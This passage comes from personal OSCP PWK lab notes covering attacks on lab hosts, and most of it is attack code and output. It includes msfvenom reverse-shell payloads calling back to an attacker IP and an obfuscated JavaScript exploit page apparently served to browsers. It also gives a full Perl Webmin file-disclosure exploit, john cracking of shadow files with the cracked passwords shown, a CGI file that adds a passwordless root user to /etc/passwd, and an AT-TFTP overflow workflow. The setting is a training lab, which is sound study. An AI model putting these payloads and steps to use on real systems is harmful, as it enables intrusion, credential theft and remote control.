# OSCP PWK Labs - pages 361-390 (10.11.0.72)

> Split from `A2.PWKLabs.pdf`
> Category: `labs`
> Pages: 361-390

## Page 361

root@kali:~/Documents/jeff# msfvenom -p windows/shell_reverse_tcp
LHOST=10.11.0.162 LPORT=22 EXITFUNC=process -b "\x00" -f js_le
No platform was selected, choosing Msf::Module::Platform::Windows from the
payload
No Arch selected, selecting Arch: x86 from the payload
Found 10 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 351 (iteration=0)
x86/shikata_ga_nai chosen with final size 351
Payload size: 351 bytes
Final size of js_le file: 1056 bytes
%uf9bd%u4c45%udb8f%ud9c7%u2474%u5af4%uc931%u52b1%u6a31%u8312
%u04c2%u9303%uae4b%u9f7a%uacbc%u5f85%ud13d%uba0c%ud10c%ucf6b
%ue13f%u9df8%u8ab3%u35ad%ufe47%u3a79%ub5e0%u755f%ue6f1%u149c
%uf571%uf6f0%u3648%uf705%u2b8d%ua5e4%u2746%u595b%u7de2%ud260
%u90b8%u07e0%u9208%u96c1%ucd02%u19c1%u65c6%u0148%u430b%uba0
2%u3fff%u6a95%uc0ce%u533a%u32fe%u9442%uad39%uec31%u5039%u2b42
%u8e43%uafc7%u45e3%u0b7f%u8915%ud8e6%u6619%u866c%u793d%ubda1
%uf23a%u1144%u40cb%ub563%u1397%uec0a%uf57d%uee33%uaadd%u6591
%ubff3%u24ab%u0c9c%ud686%u1b5c%ua591%u846e%u2109%u4dc3%ub694
%u6424%u2860%u87db%u6191%ud318%u19c1%u5c89%ud98a%u8936%u891
d%u6298%u79de%ud359%u93b6%u0c56%u9ca6%u25bc%u674d%u4057%u67
99%u3c05%u679f%uab49%u8116%uc323%u1a7e%u7adc%ud0db%u827d%u9
df1%u08be%u62f6%uf970%u7073%u09e5%u2ace%u16a0%u42e4%u842e%u9
263%ub539%uc53b%u0b6e%u8332%u3282%ub1ec%ua25e%u71d7%u1785%u
78d9%u2348%u6afd%uac94%udeb9%ufb48%u8817%u552e%u62d6%u0af9%u
e2b0%u617c%u7403%uac81%u98f5%u1930%ua740%ucdfd%ud044%u6de3%u
0baa%u9ea0%u11e1%u3681%uc0ac%u5a93%u3f4f%u62d7%ub5cc%u90a8%u
bccc%uddad%u2d4a%u4edc%u513f%u6e73%u416a


root@kali:~/Documents/jeff# gedit auora.py
^C
root@kali:~/Documents/jeff# gedit auora.py
root@kali:~/Documents/jeff# python 8000
python: can't open file '8000': [Errno 2] No such file or directory
root@kali:~/Documents/jeff# python auora.py 8000

## Page 362

[-] Web server is running at http://127.0.1.1:8000/

[-] Incoming connection from 10.11.0.162
[-] Sending exploit to 10.11.0.162 ...
[-] Exploit sent to 10.11.0.162


[-] Incoming connection from 10.11.0.162
[-] Sending exploit to 10.11.0.162 ...
[-] Exploit sent to 10.11.0.162


[-] Incoming connection from 10.11.1.251
[-] Sending exploit to 10.11.1.251 ...
[-] Exploit sent to 10.11.1.251



to see the user agent


https://developers.whatismybrowser.com/useragents/parse/#parse-useragent



Try staged payload and non staged

Also rest nicky and jeff before explit




OSVDB-119:

## Page 363

+ OSVDB-3092: /phpmyadmin/ChangeLog: phpMyAdmin is for managing
MySQL databases, and should be protected or limited to authorized hosts.
- STATUS: Completed 3050 requests (~44% complete, 23.7 minutes left):
currently in plugin 'Nikto Tests'
- STATUS: Running average: 100 requests: 0.38599 sec, 10 requests: 0.3695
sec.
+ OSVDB-3268: /icons/: Directory indexing found.
+ OSVDB-3268:
///////////////////////////////////////////////////////////////////////////////////
///////////////////////////////////////////////////////////////////////////////////
///////////////////////////////////////////////////////////////////////////////////
//////: Directory indexing found.
+ OSVDB-3288:
///////////////////////////////////////////////////////////////////////////////////
///////////////////////////////////////////////////////////////////////////////////
///////////////////////////////////////////////////////////////////////////////////
//////: Abyss 1.03 reveals directory listing when /'s are requested.
+ OSVDB-3268: /?pattern=/etc/*&sort=name: Directory indexing found.
+ OSVDB-562: /server-info: This gives a lot of Apache information. Comment
out appropriate line in httpd.conf or restrict access to allowed hosts.
+ OSVDB-3268: /?D=A: Directory indexing found.
+ OSVDB-3268: /?N=D: Directory indexing found.
+ OSVDB-3268: /?S=A: Directory indexing found.
+ OSVDB-3268: /?M=A: Directory indexing found.
+ OSVDB-3268: /?\"><script>alert('Vulnerable');</script>: Directory indexing
found.




I.T network
17 May 2018
16:27

## Page 364

26 April 2018
14:36




GET /yCerUxIC HTTP/1.1
Accept: */*
Referer: http://10.1.1.223/flatfilelogin/shout.php
Accept-Language: en-us
Accept-Encoding: gzip, deflate
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)
Host: 10.11.0.72:8080
Connection: Keep-Alive



HTTP/1.1 302 Moved

## Page 365

Content-Type: text/html
Location: /yCerUxIC?yIeHVGzKidhNQCW
Connection: Keep-Alive
Server: Apache
Content-Length: 0



GET /yCerUxIC?yIeHVGzKidhNQCW HTTP/1.1
Accept: */*
Referer: http://10.1.1.223/flatfilelogin/shout.php
Accept-Language: en-us
Accept-Encoding: gzip, deflate
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)
Host: 10.11.0.72:8080
Connection: Keep-Alive



HTTP/1.1 200 OK
Content-Type: text/html
Pragma: no-cache
Connection: Keep-Alive
Server: Apache
Content-Length: 12591



<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.0//EN">
<html>
<head>
<script>
var AdgSRaFrrJNIEPZLzogjdIGN =
'0f2817683835112418071d0d151927011e2f181c2109223a02210510121c1c200a2b10322926063d2
21d343722300e0f3e1a2c360e02113814053a153a10090322152b2d07201c06253b3f341f15011f110
8210d312c2f172a3130302d2c241d3d06040248737161143604280d181358701f051a6e180112201d
0d221e131f2c251711063013245974452633305a0a1b160937796a6c1f2617687e2e5a764954536e38
636b59785678667c5a22424f4135180112201d0d221e131f2c25171106301324222038686b671e240a
11052b3f37791a3b002922223f270c090d20256b390b220a393532390f331410191b131d1f3a0c1b30
0e310a382f0d273e20110c1a08270f0d292e1d1121093b351b120520232317201f10262b173d08232b
1803261233323f110c2518210a1e2f3b0f2c03031b0d00022137192725230e2825306e41022b21311a
39291f2d2c0204253e322a391733270c6d33183d04686b67582823264a752c35360b6923182e37081
a24222b013f0e072c3023242f002e082531123814012f12010906767a5a251c080475272225590a2a1
202311702222722140b2831290f35011d3d39012b02021b3415050d3c0b1903021422012638081e19
162a10102b3b2e2811003e071e010c0e3d1b3c2d25222d040d0e18213e161c0b23311e2c26296b544

## Page 366

4062b2663160b3b04317e6e413d0816481c1a12111e3c322507343e1c2b3239261d302f0938303e20
2f163c2f1d0c181926110c382a0a3d22203a0e34102f290211150403291f2b110d2b44556e242d320a2
a0438337c1c3e07071c273e2d772004331e390f282a3a152d3700100512300d1033141e11050e292f3
70a11322f161218111c1f210e090f1c20243b331f2f2437393a2b1d200724292f031e12607f3c0c2a1b4
42f2036240d3a2b160b002d1d06213e2f1e342a253719103c210911073834102237340d1338232417
001f2f1a262239001a3d2d281f3c2e2b2a23030c073915101031210904202628132b10487371111c28
0f023d012a2b382d332a18002b1b0a31153903310c2305132e3735151f1c0f10391905112e33150f1e
29222f380f09053026332702222a667164720c7d002e63620f7f59500d6b247a614078403d627f4e7c4
c115c2c6871720c705c7c61620f2d5c50096b247a604d71403d6f714e294c11517d6525720c7d037b30
620f780f020b6b2425624079403d62214e7c4c11517c6571720c705c2e63620f7f5e5d0e6b247a61407
f403d62254e2d4c115c7e6573720c705c2e6f620f7258500d6b2477674071403d627743734c115c7765
26720c2d537134620f725a02516b247a674d28403d62744e7d4c115c796274720c2f5c7c64620f7f5f5
d0e6b247a654d7e403d302343794c115c7f6325720c7d047c67620f7f0b020c6b247a6e4d7b403d6f74
1c2f4c115c766525720c70577130620f7f5e5d5b6b247760402f403d62264e2e4c115c2f6325720c2d5
37134620f2d0d005e6b2477614078403d647043294c1151763776720c7a527c6e620f7f5e50516b242
7614d28403d307e4e7c4c115c786871720c7d007c37620f2d0a570e6b24256f4a2f403d6f774e7c4c11
5c7f6374720c7d557c67620f2d0a505f6b247a314a2f403d65704e7c4c115c286521720c2f5d7c64620f
7f5a025d6b247a6f4d7e403d32714e724c11517e3776720c70552e35620f2d5050506b247a604d2f40
3d62214e734c11517f6575720c7d5c2e6f620f725f560e6b2477654a2f403d62704e724c115a7965257
20c70077a61620f795e50586b247767407f403d6570492d4c115c2b6522720c7d527c64620f7f58025d
6b24256f4d7f403d32714e7c4c115c776374720c7d547b30620f72595d5e6b2425341f7c403d3024482
d4c115a283727720c7d567c34620f780f50096b242562402f403d62214e7a4c115a28377a720c7d532e
6e620f2d5c50596b247767402b403d6f76437c4c11512c6526720c7d5d2e63620f795e5d5a6b247a6e
1f2d403d307f4e2a4c115c786225720c70567c67620f720b5d5e6b2470314d79403d6f7e1c7e4c115a2
86274720c7a527166620f2f5f5d5a6b2470314d7b403d6521497c4c110e2a6522720c7d002e32620f7f
5b565f6b24776e4d2c403d627e1c734c115c2b6225720c70077160620f7350020c6b24276e1c7c403d
327e1f724c110e7a6676720c7c567d34620f7f5051516b24776e4d70403d62744e724c115c7d657072
0c7d567c65620f7e58505b6b2476614c28403d637f4f7f4c115b7e6270720c7c5d7d60620f7f58575c6b
2470674c79403d65744e7a4c115c76657b720c7d547b66620f785957586b2477654d78403d62764e7
a4c115d7a6571720c7d547c67620f785b51596b2477654d78403d627549794c115b7e6571720c7d577
c64620f7e5951506b2477664a71403d62264e784c115c776522720c7c547c32620f7f5d51506b247063
4d7f403d65754e284c115c286521720c7d037c34620f7f0a500a6b24776f4d28403d63754e2f4c115b7
e6270720c7a557d65620f7e59575d6b2476674d7a403d657e4e294c115b7b6527720c7c547b60620f7
e5950516b2476634d7a403d62254e284c115d7e6473720c7c557b60620f7f0b500b6b2477654c78403
d62244e7f4c115c2c6520720c7a577d60620f785d505a6b2477354d2a403d627549784c115b7664727
20c7d037c62620f785e57506b2477364a79403d63714e7c4c115b7f6473720c7d037c34620f7f0a500d
6b2477344c7e403d65764f7e4c115c2d6270720c7a577d65620f7f0a515e6b2476674d7e403d63764f7
24c115c28647b720c7d017d62620f7858505b6b2477604d71403d63754e294c115c7c6521720c7a577
c60620f7f5e57596b2477354d2a403d65754e7d4c115d7e6277720c7d077c35620f7e0857596b24773
44d7e403d62254e284c115c2d6473720c7a547d64620f7e51575a6b2470644d2d403d657f4e7c4c115
d7f6476720c7c547c6e620f7858575e6b2477354d2a403d627e4f7a4c115d7e6274720c7c547b63620f
7f5a57516b2477354d2a403d627e497b4c115d766577720c7a567c32620f7f08575f6b24766e4c78403
d62254e284c115d7a6475720c7d077c35620f7e58575d6b2477614d70403d6576497b4c115c286521
720c7d067c33620f7e5857516b2477314d71403d62234e7f4c115b7f6270720c7c527b6f620f7e51505
e6b2476674d2b403d62724e784c115d786522720c7c567c63620f7f0d505b6b24766f4c28403d62254
e7c4c115c2a6270720c7d517c60620f785c515c6b2470634d2d403d657f4f7d4c115c2c6520720c7a5d
7d60620f785d51596b2470664c7a403d63744e734c115b786276720c7d077c35620f7f0a515c6b2477
354a79403d62254e284c115b766275720c7d067d63620f7858505b6b2470644d2c403d62254e284c1
15b7a6470720c7d077c35620f7858575b6b2476674c71403d637e4e2f4c115d7a6272720c7d517d606
20f7f5d575e6b2477354c78403d62254f7a4c115d7f6270720c7c5c7b66620f7f0857596b2470664c7f4
03d62214e294c115d7e6521720c7d037b67620f7f0f57596b2477364a78403d62254e284c115b7c627

## Page 367

1720c7d077c37620f7f0d500b6b2477334c78403d657f4f7e4c115b7d6273720c7c577c60620f7e5957
5d6b2476674a7c403d637f49784c115b796277720c7c567b64620f7e5b505e6b2477314a78403d6573
4f7d4c115b766276720c7d067b66620f7e5e575a6b2476614d7e403d65704e784c115c286521720c7a
507c33620f7e51500d6b2476674d2a403d65764e784c115d7e6276720c7c557d63620f7e50515f6b24
77634d71403d63734f7b4c115d7e6473720c7c5d7c65620f7f50505e6b2470674d2b403d622549794c
115d7e6276720c7d037c34620f7f5c51516b2477364c7b403d62264f7f4c115b766476720c7d047b626
20f7f0b515c6b2476674c7c403d657f497c4c115c766571720c7c577c63620f7859515b6b2476664c7c4
03d62254e2d4c115b776521720c7a537c32620f7859515e6b2476674c79403d65774e7d4c115b7e627
5720c7c557d67620f7859575e6b2476674c78403d65774f7d4c115c766271720c7d047c37620f7f0f57
5c6b2477314a70403d65774e2f4c115c286521720c7d507c6f620f785e51096b2476364d7a403d6577
4e794c115c786272720c7d527d67620f7f51515a6b24706e4c28403d63724e2d4c115d7a6471720c7c
547d65620f7f0f500a6b2476624a71403d65724e294c115d7e627a720c7c517b64620f7e08575d6b24
77314d2b403d62224f7b4c115c766577720c7d507b65620f7f0a50096b24776f4c28403d65764e7e4c1
15b7e6470720c7c557c63620f7859575b6b2477364a7b403d63774f7e4c115d2f6270720c7d517b626
20f7e5f51586b2470604d7f403d637f4e784c115b7c6470720c7a5c7c33620f7e5157516b2477314a78
403d62214e294c115d7b657b720c7c567c32620f7e5150096b2470674d7a403d62224f784c115c7864
74720c7d077c35620f785f51586b2477364c7b403d65774f7c4c115b766476720c7a557d65620f7e595
05c6b2476674d7c403d6377497e4c115d786473720c7d047d64620f7e59575d6b24776f4a7b403d657
f497d4c115b7a647a720c7d567d67620f785c500c6b2477314d2b403d63724f734c115b7d6522720c7
a567d60620f7f08575a6b2476674d7c403d6571497d4c115c7d6472720c7d527d67620f7e51505b6b2
477654c7d403d627e4f724c115c76647b720c7d037d67620f7f0f500a6b2476624c71403d62744e284c
115d766522720c7c557d63620f7f0d515b6b2477654a7f403d657f4f7d4c115c766271720c7c557d636
20f7e5957596b2470674d7a403d65774e784c115d2f6470720c7a557d65620f7859505e6b24766f4d7
a403d62254f7f4c115c286475720c7d037d62620f785951586b2477314d2b403d637249734c115c796
472720c7c5d7b65620f785c505c6b2477324d7b403d62234f7b4c115b7f6276720c7d037c34620f785c
500d6b2477324a78403d62224f7a4c115c286521720c7d067d62620f7e5d515f6b24776e4d28403d63
764e794c115c286521720c7d037c34620f7f0f500a6b2476664d7c403d62744f734c115c776475720c7
c537c6f620f7f5c515b6b2477604d71403d627449734c115c2c6525720c7a557c35620f785c57506b24
77654d2c403d6271497a4c115d2f6470720c7c557b63620f785a575e6b2477314d2b403d62724e724c
115c7f65727050721329246731331b090719360a35080c31122c350f072611320d3d332537251d263b
2a2f291821070a1f333e3e330e3f3d2b16011003121b170e1823311d3f07373d3c2825243b29391d3a
1f04686b67280038220f3b062e060a0d320a001612071a1c183f0435211125120e2f232c030c221d3f1
e013c1c13142f063f1b332822040337221e1522230a7e67586e4b44436e7336755962456a66655a604
9460b6c7168775b7947687d67582f4b44436e7366225b694e687477586b42444a2d73637c596b556a
766c5a690d4648676a2738593245032e3517243e03212c2006032333173d1a080f112a08183c1f2f2f1
724081d34363f242d2a182716393c0e2209241c3e1d313c2225010b3b2f0e18150f21063b071c1c120
4121536596258681d3f082606330f073332122d131f3a230b353e3327043e230d3b0127082503250b0
e0620263e38042d123e0e243a0d032c13312e031e192f013e343811303b0a251110341b0001186918
68212f13270c4c480529313a161e020134363f1f331e1a3b1d0c22230a0938240916330709051b3332
12160d2b383f0000201e0f04221b3a30031c2305191d02331e351809260216353c1d321c042c2a4708
0d2036373f597545782e234a7b595448676a25380b694d3a242117121a1338201c223c0c2236113b2
a1c09052c123b3c2403003c0c05032d171a060f263e1a2c1509331d3a210a222624201c061b250e160
c16300c260f2525262527280a2d200c2d312c67476b595f483c23253a203a1218380a1b201c0f3b173c
2e313b252d32232a1d1f1011010304293a28260e06260c1509191e103c260e0f1404213c1e0d1c1206
211b360b2222170527053f3e3331302120372b636b597850786d6708390f09313d26133934280e3d3
d14232604022a22193922142e3131232e371e030939213a0d27322627382c3f083c243c050315371f3
32f3c271334021108110602130e3e00001f11130f0331424f416e120c0d2d3f08011d043011330f0e1e
17131e323326021421101e0c323a3a242d062c0c0b213e052a0d263e291d083634142037123f1d151
b392b310a031a320a2c3207322d0a240631233c3b17010328361324351c2630171f1e3f0e36123c0e1
b0f2a172d2b082034242e302d3010211b121026380b03002108383b391f302430371304292c3a1909
312026203b2e1d1b3e07282a03383a1e031020002f3d276b54442336232e382e2e2c2a27022e11131

## Page 368

61d021e360d3a25153a182b022504093d2c2006383d071521113d113c0208040428242d2c0f28070c
3f023c38142f3910021b0c311f0215111b6b42442f2036240d3a2b160b002d1d06213e2f1e342a25371
9103c210911073834102237340d1338232417001f2f1a262239001a3d2d281f3c2e2b2a23030c07391
5101031210904202628132b1053333736391a3d0c27386723130e140c163c0e3d1b202f2d0c0a3d28
070f0c2605041f13182a04053709053b2e252226351a2a3c0e3b3f0b151d1915180d05093128030226
14230b09381e121a04242f1e10032f190f0b3a2421101f1f0a7f2f19302613240e3c283d0a251c023a10
3e1d1b0602330e1b2d1d1830141e3f0b30612d1e371d3f0b201c3010263c30341b042c032331013b2
a0b2f3d38280301100c1c38332a3e28050b3d1808282b250500310e16180d20012e310010222e3d2d
3c414d5308013b270b18280e15081406393111083d3a102d0a291d2c313f09110f20221f636a592d0a
2b232a1f251d4a0b3c3422231c0c132d3833352903010b3a7915072c27202b22303b120b0f250f3c2a
20011a350d1f0208021c3209191805152c605e2c39240f260c0a1c603626233c25002533290e09102d
0c6673252e12050c293d170d200e09050f3d1b3e1502030d022a3b1c0c3001253e101a0c3e373d0415
0b2d1c0c223b1e312d0904142c110808232d280f070006353f10080e3e0d16002a263f1e08171a0839
0f21023e5862470d062034311f2d0429686b67586952130120352c20573a003c1f290e2e1b12092279
321a033c2b011a2c37202605000020241811392809140e1e11192326012416000103313e0f2111330
a2a392f3e34203f113618170e291e1a48487b616a6c042f102635331324074419032b361930050e053
d081b2327150f0139331a380b2c2c0c373d0526113d192909030f1003232e24341a080b1f39171b042
9082c1b033452621214487371610b0c790678301b0f7b0a540c12247334492d393d66244a2f3511582
d61270b0c790678321b0f7b0a540c12247334492d393d66244a2f3511582d61270b0c790678321b0f7
b0a540c12247334492d393d66244a2f3511582d61270b0c790678321b0f7b0a540c12247334492d393
d66244a2f3511582d61270b0c790678321b0f7b0a540c12247334492d393d66244a2f3511582d61270
b0c790678321b0f7b0a540c12247334492d393d66244a2f3511582d61270b0c790678321b0f7b0a540
c12247334492d393d66244a2f3511582d61270b0c790678321b0f7b0a540c12247334492d393d66244
a2f3511582d61270b0c790678321b0f7b0a540c6c6a25380b694d21767a5a7b5244016e6d631e3b0c3
c1c3e2d321f0c03243d280b36293a4b2433291d3f015f48277a687e0200270d0f13122121300d291d3
02e3128353b0d2e27650d051c2f717e770972183e37355a3f49594808013b270b18280e1508140639
3111083d3a102d0a291d2c313f09110f20221f6d240b2a2024332a1f251d5f15';
var caWBFtbUghtdKEb = '';
for (i = 0;i<AdgSRaFrrJNIEPZLzogjdIGN.length;i+=2) {
caWBFtbUghtdKEb += String.fromCharCode(parseInt(AdgSRaFrrJNIEPZLzogjdIGN.substring(i, i+2),
16));
}
var DmdYSRmCZeCGNhPbDhKFo = location.search.substring(1);
var PNbemvtKTuaoIuC = '';
for (i=0;i<caWBFtbUghtdKEb.length;i++) {
PNbemvtKTuaoIuC += String.fromCharCode(caWBFtbUghtdKEb.charCodeAt(i) ^
DmdYSRmCZeCGNhPbDhKFo.charCodeAt(i%DmdYSRmCZeCGNhPbDhKFo.length));
}
window["eval".replace(/[A-Z]/g,"")](PNbemvtKTuaoIuC);



</script>
</head>
<body>
<span
id="fykLiakPwkgmmAlXilKfETmAWeTikoSMuwRuRRqfuhJuOrzpMqdGOrhDLgIQEbFYmFhJlKCBWPYT

## Page 369

MqpjiTy"><iframe
src="/yCerUxICxlnFAJFdXfnYodhaPomYdMSgUFeZEwkGDkvdotUfKigeSXRqSraulMkrQRwswOuGGiV
WPSQPeKxgs.gif"
onload="YXgpdXmMjbiJeZMGcnkdhTGHjQOLSpsNRJMlwvMSuksiLoVpqpCTJfQJgnBdqBQzzTUgxgYfg
OHqqMExQNI(event)" /></span></body></html>
</body>
</html>




10.11.1.141
Sunday, April 29, 2018
11:05 PM


completed NSE at 18:03, 0.22s elapsed
Nmap scan report for 10.11.1.141
Host is up, received arp-response (0.11s latency).
Not shown: 997 closed po rts
Reason: 997 resets
PORT STATE SERVICE REASON             VERSION
22/tcp open ssh syn-ack ttl 64 OpenSSH 4.0 (protocol 2.0)
| ssh-hostkey:
| 1024 fe:cd:bb:f6:36:d4:59:62:92:b4:10:e4:75:04:43:54 (DSA)
|_ 1024 9a:99:25:75:ac:04:e5:f9:f7:21:c6:f5:88:4f:12:6a (RSA)
111/tcp open rpcbind syn-ack ttl 64 2 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2          111/tcp rpcbind
|_ 100000 2          111/udp rpcbind
10000/tcp open http syn-ack ttl 64 MiniServ 0.01 (Webmin
httpd)
|_http-favicon: Unknown favicon MD5:
1F4BAEFFD3C738F5BEDC24B7B6B43285
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).
MAC Address: 00:50:56:B8:4B:46 (VMware)

## Page 370

Device type: firewall|general purpose|WAP|proxy server|PBX|media
device|broadband router


Running (JUST GUESSING): Linux 2.6.X (93%), Cisco embedded (93%), Ruckus
embedded (92%), Riverbed embedded (91%), FreeBSD 6.X (89%), Sony
embedded (88%), Zhone embedded (88%)
OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/h:cisco:sa520
cpe:/o:linux:linux_kernel:2.6.28 cpe:/h:ruckus:7363
cpe:/h:riverbed:steelhead_200 cpe:/h:cisco:uc320w
cpe:/o:freebsd:freebsd:6.2
Aggressive OS guesses: Cisco SA520 firewall (Linux 2.6) (93%), Linux 2.6.28
(93%), Linux 2.6.9 - 2.6.27 (93%), Ruckus 7363 WAP (92%), Linux 2.6.9 (92%),
Linux 2.6.30 (91%), Linux 2.6.9 (CentOS 4.4) (91%), Riverbed Steelhead 200
proxy server (91%), Linux 2.6.18 (91%), Linux 2.6.11 (90%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 49.709 days (since Sun Mar 11 00:02:03 2018)
Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=200 (Good luck!)
IP ID Sequence Generation: All zeros

TRACEROUTE
HOP RTT   ADDRESS
1 106.78 ms 10.11.1.141

NSE: Script Post-scanning.c


So we can use the module admin/webmin/file_disclousre to get a file from the
server

Now try to crack the ssh keys

http://digitaloffense.net/tools/debian-
openssl/debian_ssh_rsa_2048_x86.tar.bz2

http://scx020c07c.blogspot.co.uk/2012/09/privilege-escalation-pwnos.html

## Page 371

http://10.11.1.141:10000/session_login.cgi

the service runnning that need to be checked :

64 MiniServ 0.01 (Webmin httpd)

OpenSSH 4.0 (protocol 2.0)



PORT STATE SERVICE REASON                 VERSION
22/tcp open ssh syn-ack ttl 64 OpenSSH 4.0 (protocol 2.0)
| ssh-hostkey:
| 1024 fe:cd:bb:f6:36:d4:59:62:92:b4:10:e4:75:04:43:54 (DSA)
|_ 1024 9a:99:25:75:ac:04:e5:f9:f7:21:c6:f5:88:4f:12:6a (RSA)
111/tcp open rpcbind syn-ack ttl 64 2 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2           111/tcp rpcbind
|_ 100000 2           111/udp rpcbind
10000/tcp open http syn-ack ttl 64 MiniServ 0.01 (Webmin httpd)
|_http-favicon: Unknown favicon MD5:
1F4BAEFFD3C738F5BEDC24B7B6B43285
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).
MAC Address: 00:50:56:B8:4B:46 (VMware)
Device type: firewall|general purpose|WAP|proxy server|PBX|media
device|broadband router
Running (JUST GUESSING): Linux 2.6.X (93%), Cisco embedded (93%), Ruckus
embedded (92%), Riverbed embedded (91%), FreeBSD 6.X (89%), Sony
embedded (88%), Zhone embedded (88%)
OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/h:cisc

## Page 372

ruby /pentest/exploits/exploitdb/platforms/multiple/remote/5632.rb
192.168.56.101 bob /root/Downloads/rsa/2048



Use the script your self and get a fucking CMD log posing pussy



#!/usr/bin/perl
#          Exploit for WEBMIN and USERMIN less than 1.29x         ARBITARY
REMOTE FILE DISCLOSURE
#          Thrusday 13th July 2006
#          Vulnerability Disclosure at securitydot.net
#          Coded by UmZ! umz32.dll@gmail.com
#
#
#
#          Make sure you have LWP before using this exploit.
#          USE IT AT YOUR OWN RISK
#
#          GREETS to wiseguy, Anonymous Individual, Uquali......Jhant...
Fakhru... etc........................
#          for other.. like AHMED n FAIZ ... (GET A LIFE MAN).


use LWP::Simple;

if (@ARGV < 3) {
          print("Usage: $0 <url> <port> <filename>\n");
          print("Define full path with file name \n");
           print("Example: ./webmin.pl blah.com 10000 /etc/passwd\n");
           exit(1);
          }

           ($target, $port,$filename) = @ARGV;

         print("WEBMIN EXPLOIT !!!!! coded by UmZ!\n");
         print("Comments and Suggestions are welcome at umz32.dll [at]
         gmail.com\n");

## Page 373

print("Vulnerability disclose at securitydot.net\nI am just coding it in
           perl 'cuz I hate PHP!\n");
           print("Attacking $target on port $port!\n");
           print("FILENAME: $filename\n");


           $temp="/..%01" x 40;

my $url= "http://". $target. ":" . $port ."/unauthenticated/".$temp . $filename;

$content=get $url;
print("\n FILE CONTENT STARTED");
print("\n -----------------------------------\n");

print("$content");
print("\n -------------------------------------\n");



So we can see the passwd and shadow file, which is perfect! We used John to
crack it.

We first got both of the files, into a text file then run :

unshadow /root/Desktop/passwd.txt /root/Desktop/shadow.txt >
/root/Desktop/realass.txt

Then ran john against the realass.txt

john /root/Desktop/realass.txt --format=aix-smd5 --
wordlist=/usr/share/wordlists/rockyou.txt

//commands used to crack the shadow/passwd
It will start to crack them



root@kali:~/Downloads/lab-connection(1)# john /root/Desktop/realass.txt --
format=aix-smd5 --wordlist=/usr/share/wordlists/rockyou.txt --show

## Page 374

Invalid options combination or duplicate option: "--show"


root@kali:~/Downloads/lab-connection(1)# john /root/Desktop/realass.txt --
show



//result
bob:BUGZBUNNY:500:500::/home/bob:/bin/bash
alice:loading1:501:501::/home/alice:/bin/bash



So I managed to get the shows and pass then crack it got a ssh

Then we managed to do a lFI and call a CGI-bin file I created . THINK HOW THE
LFI WORKs! WHAT LANG IT USES SO IT DIDN’T DO PHP or sh but it execu e cgi-
bin, maybe it would be perl.

Advice next time ! Enumerate more and more and more! about the application
you are attacking what it runs and how it runs! Maybe look at the config files
within the user/share/<application name>


The CGI file created. It was a basic echo file that added user attacker to the
/etc/passwd . But look at the lang the application that you have LFI on uses!
Also if the LFI we have has high permissions then... all we need is a malicious
file to be called via that LFI... then it is like root has execute it !!! So what
malicious file we wants ?
On linux = add user to /etc/passwd or add a user but the file that contains
that must be in the language the application that is the caller speaks!

But the file was created as ".cgi" that is why it worked!!

Next time create multiple extension files and have something simple if you
have LFI or some sort of command exec and it has ROOT privileged .


[bob@fc4 tmp]$ cat test.cgi

## Page 375

echo "attacker::0:0:attacker:/root:/bin/bash" >> /etc/passwd

[bob@fc4 tmp]$ cat vuln.cgi

echo "attacker::0:0:attacker:/root:/bin/bash" >> /etc/passwd


Ssh keys :

[root@fc4 .ssh]# cat authorized_keys
ssh-rsa
AAAAB3NzaC1yc2EAAAABIwAAAQEAzx6C2kxbb2qPx9eRyW072CYpMhpa2zAlz
gdBcElRS49cvTJlDcjqvC8DlpZL9FplzcfpCmD2xisb0VdHUtG2iteYQG5WaxUEeHd
4t9XRqA9zCU3QjKq4jIDoT1A54HYLoEBk/jTxjUbaczfoFSgcZEOivBIZEM6usJW4g
Dgbpok1UoxHfmn7rRs43rgBKxKMpFZyp0+MsDlvKMZUie6F0mY60E2YSlwoyLAJ
Ki0q1/oWB5Kmd3YtP20LIsVqvmbX7zcMXwXgztff0Wxj1dps0x6i1StYx1l14sU84c
omlceyZjzeYpqMoL+4OtWt4goqTqpiQasnXfv2vhNvCQXQaQ== root@explorer

## Page 376

So the attack was



10.11.1.226
04 May 2018
15:07




The nmap enumeration scan showed the machine only works on two ports,
RDP and FTP :



Initiating NSE at 10:18
Completed NSE at 10:18, 0.00s elapsed

## Page 377

Nmap scan report for 10.11.1.226
Host is up, received arp-response (0.33s latency).
Not shown: 998 filtered ports
Reason: 998 no-responses
PORT     STATE SERVICE         REASON         VERSION
21/tcp open ftp            syn-ack ttl 128 GuildFTPd
3389/tcp closed ms-wbt-server reset ttl 128
MAC Address: 00:50:56:89:55:6F (VMware)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows



 So the service GuildFTPd accepts anonymous user login, so we can login and
check the files.

The C drive was shared on the FTP managed to check the FTP and the
install.log and also the servers py which showed it installed

C:\Program Files\Allied Telesyn\AT-TFTP Server 1.9\bwcc32.dll

So I looked for exploits on both of them, it turned that exploits for AT-TFTP was
there.

So after looking around I managed to find a metasploit module which failed to
work but then a python script that contains the exploit from metasploit which I
had to modify:

The link :
https://github.com/Re4son/AT-
TFTP_Long_Filename/blob/master/attftp_long_filename.py
Reference https://xz.aliyun.com/t/7
https://netsec.ws/?p=262

I had to modify parts of the scripts I will save the script to the gdrive
 change the shellcode add the payload into it.

//the machine is a server 2003 sp1 but for somerason the xp sp3 works ..
msfvenom -p windows/meterpreter/reverse_nonx_tcp LHOST=10.11.0.162 LPORT=4444 R > payload

## Page 378

perl -e 'print "\x81\xec\xac\x0d\x00\x00"' > stackadj

cat stackadj payload > shellcode

cat shellcode | msfvenom -e x86/shikata_ga_nai -b "\x00" -a x86 --platform win -f python




//how to execute the script

python atfp.py 10.11.1.226 69 10.11.0.72




//poc of the shell connecting back


payload => windows/meterpreter/reverse_nonx_tcp
